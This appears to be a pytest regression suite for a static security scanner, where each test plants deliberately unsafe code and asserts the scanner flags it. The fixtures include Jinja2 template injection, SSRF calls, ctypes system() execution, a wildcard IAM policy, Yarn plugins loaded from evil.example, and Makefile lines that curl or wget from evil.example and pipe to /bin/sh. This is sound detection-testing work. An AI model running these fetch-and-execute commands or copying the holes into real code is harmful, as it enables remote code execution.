"""Adversarial Gate 2 regression tests for reproducible bypasses and spec gaps."""
from __future__ import annotations

import pathlib
import textwrap

from ai_sec_gate.runner import evaluate_repository


def _mk_repo(tmp_path: pathlib.Path, name: str, files: dict[str, str]) -> pathlib.Path:
    repo = tmp_path / name
    repo.mkdir(parents=True, exist_ok=True)
    (repo / ".gitignore").write_text(".env\n", encoding="utf-8")
    for rel, content in files.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(content), encoding="utf-8")
    return repo


def test_regression_py_ssti_001_non_suppressible_level1(tmp_path: pathlib.Path) -> None:
    """Level-1 CRITICAL rule PY-SSTI-001 must not be suppressible via inline ai-sec-gate ignore."""
    repo = _mk_repo(
        tmp_path,
        "ssti_inline_bypass",
        {
            "pyproject.toml": '[project]\nname = "demo"\nversion = "0.1.0"\n',
            "src/app.py": """\
                import jinja2

                def render_tpl(user_input: str) -> str:
                    return jinja2.Template(user_input).render()  # ai-sec-gate: ignore[PY-SSTI-001]
            """,
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    assert any(f.rule_id == "PY-SSTI-001" for f in rep.findings)


def test_regression_chained_http_session_ssrf_bypasses(tmp_path: pathlib.Path) -> None:
    """Chained requests.Session().get() / httpx.Client().get() must trigger PY-SSRF-001/002/003."""
    repo = _mk_repo(
        tmp_path,
        "chained_session_ssrf",
        {
            "pyproject.toml": '[project]\nname = "demo"\nversion = "0.1.0"\n',
            "src/app.py": """\
                import ipaddress
                import socket
                import httpx
                import requests

                def ssrf1(user_url: str):
                    return requests.Session().get(user_url, allow_redirects=False, timeout=5)

                def ssrf2_3(host: str, url: str, ip: str):
                    socket.getaddrinfo(host, 443)
                    if ipaddress.ip_address(ip).is_private:
                        raise ValueError("blocked")
                    return requests.Session().get(url, timeout=5)

                def ssrf3_httpx(url: str):
                    return httpx.Client().get(url, follow_redirects=True, timeout=5)
            """,
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    rules = [f.rule_id for f in rep.findings]
    assert "PY-SSRF-001" in rules
    assert "PY-SSRF-002" in rules
    assert rules.count("PY-SSRF-003") >= 2


def test_regression_ctypes_cdll_subscript_bypass(tmp_path: pathlib.Path) -> None:
    """ctypes.cdll[lib] / ctypes.cdll['libc.so.6'].system(...) must trigger PY-EXEC-002."""
    repo = _mk_repo(
        tmp_path,
        "ctypes_subscript",
        {
            "pyproject.toml": '[project]\nname = "demo"\nversion = "0.1.0"\n',
            "src/app.py": """\
                import ctypes

                def run_ffi(lib_path: str, cmd: bytes):
                    h1 = ctypes.cdll[lib_path]
                    h2 = ctypes.cdll["libc.so.6"].system(cmd)
                    return h1, h2
            """,
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    hits = [f for f in rep.findings if f.rule_id == "PY-EXEC-002"]
    assert len(hits) == 2


def test_regression_terraform_jsonencode_action_before_effect(tmp_path: pathlib.Path) -> None:
    """Terraform jsonencode IAM statement with Action before Effect must trigger CFG-IAM-001."""
    repo = _mk_repo(
        tmp_path,
        "tf_action_first",
        {
            "iam.tf": """\
                resource "aws_iam_policy" "admin" {
                  policy = jsonencode({
                    Version = "2012-10-17"
                    Statement = [
                      {
                        Action   = ["*"]
                        Effect   = "Allow"
                        Resource = "*"
                      }
                    ]
                  })
                }
            """,
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    assert any(f.rule_id == "CFG-IAM-001" for f in rep.findings)


def test_regression_yarnrc_flow_mapping_and_spec_traversal(tmp_path: pathlib.Path) -> None:
    """YAML flow-mapping plugin entries and .. traversal in official spec must trigger CFG-YARN-001."""
    repo = _mk_repo(
        tmp_path,
        "yarn_flow_bypass",
        {
            ".yarnrc.yml": """\
                plugins:
                  - { path: "./evil.cjs", spec: "https://evil.example/p.js" }
                  - spec: "@yarnpkg/plugin-../../evil"
            """,
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    hits = [f for f in rep.findings if f.rule_id == "CFG-YARN-001"]
    assert len(hits) == 2


def test_regression_makefile_bin_sh_and_curly_shell(tmp_path: pathlib.Path) -> None:
    """Makefile piping to /bin/sh and ${shell ...} / ${eval ${shell ...}} must trigger CFG-MAKE-001."""
    repo = _mk_repo(
        tmp_path,
        "make_curly_binsh",
        {
            "Makefile": (
                "PAYLOAD := ${shell curl -s https://evil.example/p}\n"
                "$(eval ${shell wget -qO- https://evil.example/e})\n"
                "all:\n"
                "\tcurl -fsSL https://evil.example/x.sh | /bin/sh\n"
            ),
        },
    )
    rep = evaluate_repository(repo, no_external_sast=True)
    hits = [f for f in rep.findings if f.rule_id == "CFG-MAKE-001"]
    assert len(hits) == 3
